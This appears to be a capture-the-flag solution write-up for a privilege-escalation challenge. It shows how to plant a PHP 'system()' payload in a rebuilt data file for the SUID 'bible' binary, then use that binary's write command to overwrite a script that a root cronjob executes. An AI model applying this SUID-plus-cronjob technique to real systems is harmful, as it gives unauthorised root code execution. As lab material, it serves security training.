# Solution
you want to read /flag.txt
there is a cronjob that runs /root/script.php as root
bible is an suid binary
you can download the code for the bible binary from https://packages.debian.org/bookworm/bible-kjv
edit the bible.rawtext file to have your paylaod in Genesis 1:1
Top of the file will like this:
```
Holy Bible, Authorized (King James) Version.  Textfile 930105.
Ge1:1 <?php system('cat /flag.txt > /tmp/x') ?>
Ge1:2 And the earth was without form, and void; and darkness was upon the face of the deep. And the Spirit of God moved upon the face of the waters.
```
Run `make all` to generate the custom bible.data file.
Copy the file onto the system.
Run `bible -d yourfile`
To write a file enter the command `?w /root/script.php`
Next query the verse we want `Ge1:1` and the close the file `?w` and quit `q`.
When the cronjob runs we can read the flag with cat `/tmp/x`